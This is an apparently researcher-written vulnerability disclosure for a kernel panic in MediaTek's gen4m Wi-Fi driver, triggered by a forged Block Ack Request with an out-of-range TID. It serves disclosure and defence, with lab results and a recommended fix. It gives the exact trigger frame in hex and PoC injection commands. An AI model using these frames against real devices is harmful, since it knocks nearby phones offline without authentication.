# Remote WLAN Kernel Panic via Unchecked Block Ack Request TID in MediaTek gen4m

> **Public sanitized copy:** MAC addresses, SSIDs, and lab-device identifiers have been replaced with synthetic values or omitted. Raw victim logs and evidence dumps are withheld. Target firmware build identifiers are retained for reproducibility.

**Target:** Redmi tanzanite (MT6789), Android 14, kernel `5.10.209-android12-9-00019-g4ea09a298bb4-ab12292661`  
**Module:** `wlan_drv_gen4m_6789.ko`  
**Build ID:** `8c1d8558cae9ec3e9be24c102cdcefd9f3a9d116`  
**SHA-256:** `984c1683c811b66b7a5b9c78af18a03d28c230875196609c4dd1134f77cdcd69`  
**Vulnerable functions:** `qmProcessBarFrame` @ `0x64ac0`, `qmHandleRxReorderWinShift` @ `0x64bd4`  
**Trap site:** `qmHandleRxReorderWinShift+0x1e8` (`0x64dbc`, `brk #0x5512`)  
**Bug class:** Improper validation of array index / UBSAN bounds trap → kernel panic (CWE-129)  
**Trigger:** 802.11 Block Ack Request (control subtype 8, FC `0x0084`) with BAR Control TID 8–15  
**Authentication:** None over the air; target must be associated to an AP  
**Preconditions:** Active pairwise WTBL entry matching the BAR TA; firmware must forward the BAR to the host driver  
**Observed impact:** Kernel panic and automatic reboot (confirmed on release build with UBSAN traps)  
**Real-world caveat:** Firmware on the tested WPA2/802.11n/WMM APs did not forward invalid TID BARs to the host driver. The panic was reproduced against a local 11g/WMM-disabled AP.

---

## 1. Summary

`qmProcessBarFrame()` extracts the 4-bit TID from the BAR Control field of an incoming 802.11 Block Ack Request and passes it to `qmHandleRxReorderWinShift()` without validating it against `CFG_RX_MAX_BA_TID_NUM` (8).

`qmHandleRxReorderWinShift()` indexes an 8-entry per-TID reorder-queue pointer table using the attacker-controlled TID. The target kernel was built with UBSAN bounds traps, so the compiler-emitted bounds check takes the trap branch at `0x64dbc` (`brk #0x5512`). This raises an unexpected kernel BRK exception at EL1, kills the WLAN `main_thread`, and reboots the device through MediaTek `mrdump`/panic handling.

The bug is reachable over the air by a frame that spoofs the associated AP's BSSID as the BAR Transmitter Address (`TA`) and the victim's MAC as the Receiver Address (`RA`). No WPA/WPA2 key material is required because BAR is an unprotected 802.11 control frame.

Two important reachability findings were established on the test device:

1. On a local **open, 11g, WMM-disabled AP**, a forged TID 8 BAR reliably panicked the victim.
2. On the tested **WPA2/802.11n/WMM router** and a **test open 802.11n/WMM AP**, forged TID 8 BARs did **not** panic the victim. A spoofed TID 0 BAR with an in-window SSN did reach `qmHandleRxReorderWinShift` and shifted the reorder window, proving that spoofed BAR delivery and WTBL matching worked; the invalid TID 8 frames were therefore filtered before the host driver.

The host-driver bug is real and fixed upstream, but its practical exploitability depends on firmware forwarding invalid-TID BARs, which appears to be gated when WMM/HT reordering is active.

---

## 2. Target and Binary Facts

| Item | Value |
|---|---|
| Device | Redmi tanzanite (MT6789) |
| Android / kernel | Android 14 / `5.10.209-android12-9-00019-g4ea09a298bb4-ab12292661` |
| WLAN module | `wlan_drv_gen4m_6789.ko` |
| Build ID | `8c1d8558cae9ec3e9be24c102cdcefd9f3a9d116` |
| Module SHA-256 | `984c1683c811b66b7a5b9c78af18a03d28c230875196609c4dd1134f77cdcd69` |
| Vulnerable functions | `qmProcessBarFrame` @ `0x64ac0`, `qmHandleRxReorderWinShift` @ `0x64bd4` |
| Trap site | `0x64dbc` = `qmHandleRxReorderWinShift+0x1e8` (`brk #0x5512`) |
| Disassembler | `/usr/lib/llvm-16/bin/llvm-objdump` |

The module is ARM64 relocatable and not stripped; symbols and function boundaries are available.

---

## 3. Reachability Path

```text
802.11 Block Ack Request (control subtype 8, FC 0x0084)
  -> nicRxProcessDataPacket               0x5acc0
  -> qmHandleRxPackets                    0x631e8
       BAR dispatch at 0x639f0; checks (FC & 0xfc) == 0x84
       call qmProcessBarFrame at 0x63a14
  -> qmProcessBarFrame                    0x64ac0
  -> qmHandleRxReorderWinShift            0x64bd4
       0x64c30 cmp  w9, #8
       0x64c34 b.hs 0x64dbc
       0x64dbc brk  #0x5512
```

### 3.1 BAR parsing in `qmProcessBarFrame`

`qmProcessBarFrame` reads the following fields from the RFB frame payload:

```text
frame+0x00  Frame Control (u16 little-endian)
frame+0x04  RA (6 bytes)
frame+0x0a  TA (6 bytes)
frame+0x10  BAR Control (u16 little-endian)
frame+0x12  BAR Info / Starting Sequence Control (u16 little-endian)
```

Relevant disassembly:

```text
64ad0  ldr  x8, [x1, #0x50]        ; frame data pointer
64adc  ldrh w9, [x8, #0x10]        ; BAR Control
64ae0  lsr  w9, w9, #12            ; TID = BAR Control[15:12]
64ae4  strb w9, [x1, #0x96]        ; store TID in RFB
64ae8  ldrh w9, [x8, #0x12]        ; BAR Info
64af4  lsr  w9, w9, #4             ; SSN = BAR Info[15:4]
64af8  strh w9, [x1, #0x94]        ; store SSN in RFB
```

It then scans the 32-entry WTBL at `adapter+0xe0728` (stride `0xb` bytes) for an entry satisfying:

- `ucUsed != 0`
- `ucPairwise != 0`
- entry MAC equals the BAR `TA` (`frame+0x0a..0x0f`)
- `ucStaIndex < 0x1b` (`CFG_STA_REC_NUM = 27`)

The matched `ucStaIndex`, BAR TID, and BAR SSN are passed to `qmHandleRxReorderWinShift` at `0x64b8c`.

### 3.2 Missing TID bounds check

`qmHandleRxReorderWinShift` starts at `0x64bd4`. It validates the STA record index and `fgIsInUse`, then uses the TID directly as a table index:

```text
64c28  and  w9, w2, #0xff          ; TID passed from qmProcessBarFrame
64c2c  mov  w22, w2
64c30  cmp  w9, #0x8               ; CFG_RX_MAX_BA_TID_NUM == 8
64c34  b.hs 0x64dbc                ; compiler-inserted UBSAN bounds trap
64c38  add  x8, x8, w22, uxtb #3   ; x8 = STA_REC + TID*8
64c3c  ldr  x23, [x8, #0xc10]      ; reorder queue pointer array
...
64dbc  brk  #0x5512                ; UBSAN bounds trap
```

The BAR Control TID field is four bits wide and can represent 0–15. Values 8–15 are outside the driver's 8-entry receive reorder array. Because the target module was compiled with `-fsanitize=bounds -fsanitize-trap=bounds`, the compiler-inserted bounds check branches to `brk #0x5512`.

The trap fires before any reorder queue pointer is dereferenced, so this build produces a deterministic kernel BRK exception rather than a memory-corruption primitive. A build without UBSAN traps would instead index outside the eight-entry table.

---

### 3.3 Additional call path — delayed BAR firmware event

A second direct caller of `qmHandleRxReorderWinShift` is `nicEventHandleDelayBar` (`0x713ac`), registered for firmware event ID `0xB5` in `arEventTable` (CFI stub `0x18a2d8`). It calls `qmHandleRxReorderWinShift` at `0x7145c`.

The handler parses a firmware event containing up to 80 8-byte BAR records:

```text
event+0x0c  ucEvtVer    must be 0
event+0x0d  ucBaNum     must be < 0x51
entry+0x00  u16 SSN
entry+0x02  u8  ucTid   <-- no host validation
entry+0x03  u8  ucStaIdx
entry+0x04  u8  ucStoredCnt
```

`qmHandleRxReorderWinShift` still validates that `ucStaIdx` is in range and references an in-use `STA_REC`, but it checks the TID only after the STA check. A valid STA index combined with TID ≥ 8 therefore reaches the same `brk #0x5512` trap at `0x64dbc`.

This path bypasses `qmProcessBarFrame` and its WTBL lookup, but the event payload is generated by firmware — an attacker cannot inject it directly. Whether firmware can emit an invalid TID in event `0xB5` is unverified. This is an additional ingress path to the same missing bounds check, not a separate vulnerability; the upstream fix in `qmHandleRxReorderWinShift` covers both callers.

---

## 4. Trigger Frame

Minimal 20-byte BAR:

```text
84 00 00 00 <RA:6> <TA:6> 00 80 00 00
```

| Offset | Length | Field | Value |
|---|---|---|---|
| `0x00` | 2 | Frame Control | `0x0084` — control type, subtype 8 (BAR) |
| `0x02` | 2 | Duration | `0x0000` |
| `0x04` | 6 | RA | victim STA MAC (client mode) |
| `0x0a` | 6 | TA | current AP BSSID; must match active pairwise WTBL entry |
| `0x10` | 2 | BAR Control | `0x8000` → TID = 8 |
| `0x12` | 2 | BAR Info | `0x0000` → SSN = 0 |

Example against the `LAB-ROUTER-WMM` test association:

```text
8400000002aabbccdd1102aabbccdd0100800000
```

In client mode:

- `RA` = victim STA MAC.
- `TA` = AP BSSID of the network the victim is currently associated to.
- The AP does not need to be attacker-controlled; the attacker spoofs the AP's BSSID in the TA field.

In SoftAP mode on the victim, the roles reverse: `RA` is the victim AP's MAC and `TA` is an associated client MAC present in the victim's pairwise WTBL.

### 4.1 Delivery requirement

The BAR must be delivered to the host driver as a BAR/control packet. This is decided by the WLAN firmware, not by the host driver. The host driver's `qmHandleRxPackets` BAR branch is gated by `rfb+0x83 == 0`, which is populated from the firmware RX descriptor classification in `nic_rxd_v1_sanity_check`. Firmware-side filtering of invalid TIDs therefore prevents the vulnerable host path from being reached.

---

## 5. Lab Validation

Validation was performed only on a disposable Redmi tanzanite device in a local RF test setup.

### 5.1 Setup

- Victim: disposable Redmi tanzanite, MT6789, Android 14, Wi-Fi enabled.
- Injector: Realtek USB adapter `wlan0` in monitor mode.
- First controlled AP: `wlp2s0` running hostapd as open `LAB-AP-11G`, channel 6, `hw_mode=g`, `ieee80211n=0`, `wmm_enabled=0`.
- A second host radio could not reliably capture injected frames, so delivery verification was done on the victim using the driver's own BAR debug logs.

### 5.2 Confirmed kernel panic on the non-WMM open AP

The victim associated to `LAB-AP-11G`, and the PoC sent TID 8 BAR frames with:

```text
RA = victim STA MAC
TA = 02:aa:bb:cc:dd:02 (local AP BSSID)
BAR Control = 0x8000 (TID 8)
```

The victim rebooted. The recovered pstore trace (`/sys/fs/pstore/console-ramoops-0`; raw log withheld) contains:

```text
[ 1144.907904] Unexpected kernel BRK exception at EL1
[ 1144.907952] Internal error: BRK handler: f2005512 [#1] PREEMPT SMP
[ 1144.965807] pc : [0xffffffd6532cedbc] qmHandleRxReorderWinShift+0x1e8/0x1ec [wlan_drv_gen4m_6789]
[ 1144.966065] lr : [0xffffffd6532ceb90] qmProcessBarFrame+0xd0/0x114 [wlan_drv_gen4m_6789]
```

Call trace:

```text
qmHandleRxReorderWinShift+0x1e8/0x1ec [wlan_drv_gen4m_6789]
qmProcessBarFrame+0xd0/0x114 [wlan_drv_gen4m_6789]
qmHandleRxPackets+0x830/0xda4 [wlan_drv_gen4m_6789]
nicRxProcessDataPacket+0x370/0x544 [wlan_drv_gen4m_6789]
nicRxProcessRFBs+0x4a8/0x6bc [wlan_drv_gen4m_6789]
main_thread+0x66c/0x1464 [wlan_drv_gen4m_6789]
kthread+0x150/0x200
ret_from_fork+0x10/0x30
```

Register state at the trap confirms the attacker-controlled TID reached the bounds check:

```text
x22 = 0x8            ; TID 8
x2  = 0x8            ; TID argument
x9  = 0x8            ; value compared against #8
x25 = 0x84           ; BAR Frame Control low byte
x3  = 0x0            ; SSN 0
x1  = 0x0            ; matched WTBL/STA index 0
x8  = ...fd518       ; adapter + 0x518 (STA_REC storage)
```

`0x64bd4 + 0x1e8 = 0x64dbc`, which is exactly `brk #0x5512`. The `BRK handler: f2005512` immediate also contains `0x5512`, matching the LLVM UBSAN trap encoding.

Observed impact: full device reboot via MediaTek `mrdump`/panic handling. The capture ends at the call trace; the device did not remain usable.

### 5.3 Real WPA2/802.11n/WMM router testing

Testing was repeated with the victim connected to a test WPA2/802.11n/WMM router (`LAB-ROUTER-WMM`):

```text
SSID:            LAB-ROUTER-WMM
BSSID:           02:aa:bb:cc:dd:01
STA MAC:         02:aa:bb:cc:dd:11
Security:        WPA2-PSK
Wi-Fi standard:  802.11n, 72 Mbps link
Frequency:       2462 MHz (channel 11)
```

Results:

1. **Real BAR capture:** Over-the-air capture showed the AP sending legitimate BARs with `TA=02:aa:bb:cc:dd:01` and `RA=02:aa:bb:cc:dd:11`. The AP had active TIDs 0, 3, 4, and 5, confirming WMM/Block Ack operation.
2. **TID 8 injection:** 300 valid TID 8 BAR frames were sent with the correct RA/TA on channel 11. No crash occurred; the victim remained associated and pingable.
3. **Spoofed-BAR delivery control (TID 0):** A forged TID 0 BAR with an in-window SSN was injected. The victim's driver logged the exact expected window jump:
   ```text
   [ 1635.857493] qmHandleRxReorderWinShift:(RX INFO) BAR: update WinStart from 1923 to 2290, LastRcvdSN=1922
   ```
   This proves that the spoofed BAR reached `qmHandleRxReorderWinShift`, matched the victim's AP WTBL entry, and passed the host path. The only difference between the TID 0 and TID 8 frames was the BAR Control TID nibble.
4. **Variant sweep:** A 46-variant sweep was run against the same association, covering:
   - TIDs 8–15,
   - Frame Control high-byte/protocol-version variants,
   - BAR Control low-bit variants with `TID_INFO=8`,
   - frame lengths 16–36 bytes,
   - exploratory Multi-TID-shaped BARs.

   None caused a crash.

5. **Open 802.11n/WMM AP:** The victim was also associated to a test open AP (`LAB-OPEN-11N`, BSSID `02:aa:bb:cc:dd:03`, channel 6, 802.11n, 72 Mbps). 300 TID 8 BAR frames with the correct RA/TA also produced no crash.

### 5.4 Interpretation

The host driver bug is confirmed. The remaining gate is firmware-side BAR handling:

- A forged TID 0 BAR is forwarded to the host and reaches `qmHandleRxReorderWinShift`.
- A forged TID 8 BAR with identical addressing, length, and rate is not delivered to the host on the tested WPA2/802.11n/WMM and open 802.11n/WMM associations.
- The earlier crash occurred on an open, **11g, WMM-disabled** AP.

This strongly suggests that the WLAN firmware drops or handles invalid TID ≥ 8 BARs when WMM/HT reordering is active, before forwarding them to the host driver. The exact contribution of encryption versus WMM versus 802.11n was not fully isolated because the controlled WPA2 11g/WMM-off and open 11n/WMM-on isolation tests were not completed.

A later local WMM+11n association test was inconclusive: WMM was negotiated, but the victim established only a TX BA agreement (no downlink RX reorder queue), and neither TID 0 nor TID 8 produced a host-driver BAR log. That run did not establish whether the firmware gate is specifically WMM/11n, and it is not included as a negative result. The next test should keep downlink traffic active so an RX BA/reorder queue exists, confirm TID 0 delivery on the target, and then compare TID 8.

---

## 6. Security Impact

### Confirmed

- **Unauthenticated adjacent kernel panic/DoS:** an attacker within RF range can crash and reboot an associated victim using a forged 802.11 BAR control frame with an invalid TID.
- **No credentials or AP control required in principle:** the BAR is an unprotected control frame and the TA can be spoofed to the current AP BSSID. Addresses are visible in cleartext 802.11 headers.
- **Deterministic crash on the tested vulnerable build:** the invalid TID reaches `brk #0x5512` and triggers the kernel panic path.

### Practical limitations observed

- On the tested WPA2/802.11n/WMM router and test open 802.11n/WMM AP, the firmware did not forward invalid-TID BARs to the host driver, so the PoC did not trigger there.
- The confirmed live crash used an open, 11g, WMM-disabled AP.
- The exact firmware condition that enables forwarding (non-WMM, non-HT, lack of active BA reordering, or another state difference) has not been fully isolated.
- No memory corruption, arbitrary read/write, or code execution was demonstrated in this build. The UBSAN trap converts the out-of-bounds index into a panic before the indexed access executes.

### Indicative severity

For the confirmed lab condition (victim associated to a non-WMM/non-HT AP), an indicative CVSS v3.1 score is:

```text
CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H  (6.5 Medium)
```

This is an indicative score only. Real-world scoring should account for the firmware gating observed on typical WMM/802.11n APs, which may raise attack complexity or limit applicability to legacy/non-WMM deployments.

---

## 7. PoC Tooling

| Tool / file | Purpose |
|---|---|
| `tools/bar_poc.py` | BAR frame builder, pcap generator, manual injection, optional AP-side and over-the-air STA/BSSID discovery, guaranteed crash path `--tid 8` |
| `tools/bar_auto_poc.py` | End-to-end open-lab-AP orchestration: hostapd + dnsmasq + victim auto-connect + injection, with WMM/HT options |
| `tools/bar_variants_poc.py` | 46-variant BAR parser/firmware-filter sweep |
| `configs/hostapd_open_11g_wmm0.conf` | Open 11g/WMM-off hostapd config used for the confirmed crash |
| `configs/hostapd_open_11g_wmm1.conf` | Open 11g/WMM-on config for WMM isolation |
| `configs/hostapd_open_11n_wmm1.conf` | Open 11bgn mixed/WMM-on config emulating a typical router |
| `configs/hostapd_wpa2_11g_wmm0.conf` | WPA2-PSK/11g/WMM-off hostapd config for encryption isolation |
| `pcaps/bar_tid0_control.pcap` | Sanitized TID 0 control pcap (synthetic RA/TA, SSN 1000) |
| `pcaps/bar_tid8_trigger.pcap` | Sanitized 100-frame TID 8 trigger pcap (synthetic RA/TA) |

Representative confirmed-crash invocation:

```bash
sudo python3 tools/bar_auto_poc.py \
  --lab-only \
  --ap-iface wlp2s0 \
  --inject-iface wlan0 \
  --channel 6 \
  --tid 8 \
  --victim-serial auto
```

Representative manual injection:

```bash
sudo python3 tools/bar_poc.py \
  --lab-only \
  --iface wlan0 \
  --channel 6 \
  --topology client \
  --ra <victim_sta_mac> \
  --ta <ap_bssid> \
  --tid 8 \
  --ssn 0 \
  --repeat 100 \
  --batches 3 \
  --inter 0.005 \
  --restore
```

---

## 8. Recommended Fix

Validate the BAR TID before passing it to the reorder-window handler, and reject invalid/reserved TID values:

```c
/* In qmProcessBarFrame(), before calling qmHandleRxReorderWinShift(): */
u8 tid = (bar_control >> 12) & 0xF;

if (tid >= CFG_RX_MAX_BA_TID_NUM)
    return; /* or drop/stat increment */
```

The same bounds check belongs defensively at the start of `qmHandleRxReorderWinShift()` rather than relying on a compiler-inserted UBSAN trap:

```c
if (tid >= CFG_RX_MAX_BA_TID_NUM)
    return;
```

Additional hardening:

- Validate that the received BAR frame length is at least 20 bytes before reading BAR Control/Info.
- Validate the matched WTBL `ucStaIndex` and STA record state before indexing.
- Treat BAR TID values 8–15 as invalid/reserved for receive reordering.

Public gen4m commit `d1208209` (2025-03-07, `[ALPS09812521] wlan: Fix boundary check to prevent overflow`) adds the TID boundary check in `qmHandleRxReorderWinShift`. The target binary lacks this check and instead contains the compiler-inserted UBSAN trap.

---

## 9. Public-Fix Status

- The exact fix exists in public MediaTek gen4m source ([`d1208209`](https://github.com/moto-mt6878/android_kernel_motorola_mt6878-mediatek_modules/commit/d1208209110c998bc18f80dce6b886b112468247) / `ALPS09812521`).
- The target module build (`8c1d8558...`) predates/does not contain that fix.
- The firmware-gating observation (invalid-TID BARs not reaching the host on WMM/802.11n associations) is a test-environment finding and may be useful for impact assessment, but it does not change the fact that the host-driver fix already exists upstream.

---

## 10. Public Evidence Artifacts

Raw victim logs, pstore dumps, and host captures are withheld because they contain device/network identifiers. The published repository includes sanitized trigger artifacts with synthetic MAC addresses and SSIDs:

| File | Description |
|---|---|
| `pcaps/bar_tid0_control.pcap` | TID 0 BAR control frame (RA `02:00:00:00:00:11`, TA `02:00:00:00:00:22`, SSN 1000) |
| `pcaps/bar_tid8_trigger.pcap` | 100-frame TID 8 BAR trigger (same synthetic RA/TA, SSN 0) |
| `configs/hostapd_open_11g_wmm0.conf` | Reproduces the confirmed non-WMM 11g association |
| `configs/hostapd_open_11g_wmm1.conf` | WMM-only isolation |
| `configs/hostapd_open_11n_wmm1.conf` | WMM + 11n router-like association |
| `configs/hostapd_wpa2_11g_wmm0.conf` | Encryption isolation |

SHA-256:

```text
c979902e2d58897254263bff748c92ee51a999f8a547d923a40d05b96c5b0fb8  pcaps/bar_tid0_control.pcap
a46826e3d3710a619d8d0857aa5acf37db2c9c50ff9c8d17d3e8a081153af3fe  pcaps/bar_tid8_trigger.pcap
```

---

## 11. Notes / Caveats

- `qmProcessBarFrame` performs no TID validation before calling `qmHandleRxReorderWinShift`; the TID is derived directly from the attacker-controlled BAR Control nibble.
- `BRK handler: f2005512` and `pc = qmHandleRxReorderWinShift+0x1e8` uniquely identify the compiler-inserted UBSAN bounds trap at `0x64dbc`.
- The victim must have an active pairwise WTBL entry matching TA. In client mode, the real AP's BSSID provides that entry; an attacker can spoof TA to the AP BSSID without controlling the AP.
- Over-the-air addresses (`RA`, `TA`, `BSSID`) are visible in cleartext 802.11 headers. MAC randomization does not prevent passive discovery of the currently associated STA MAC.
- Firmware behavior is the main remaining variable. A follow-up controlled matrix should isolate:
  1. open + 11g + WMM off (known crash),
  2. open + 11g + WMM on,
  3. open + 11n + WMM on,
  4. WPA2 + 11g + WMM off.
- Until that matrix is completed, the strongest validated claim is: **remote kernel panic on a non-WMM/11g association, with firmware-side TID filtering preventing the same trigger on the tested WMM/802.11n associations.**
- The delayed-BAR firmware event path (`nicEventHandleDelayBar`, event `0xB5`) reaches the same vulnerable function with an unchecked event TID. Firmware-side TID handling for that event is not yet verified.
- Raw evidence logs are withheld from the public repository; only sanitized pcaps and representative excerpts are published.
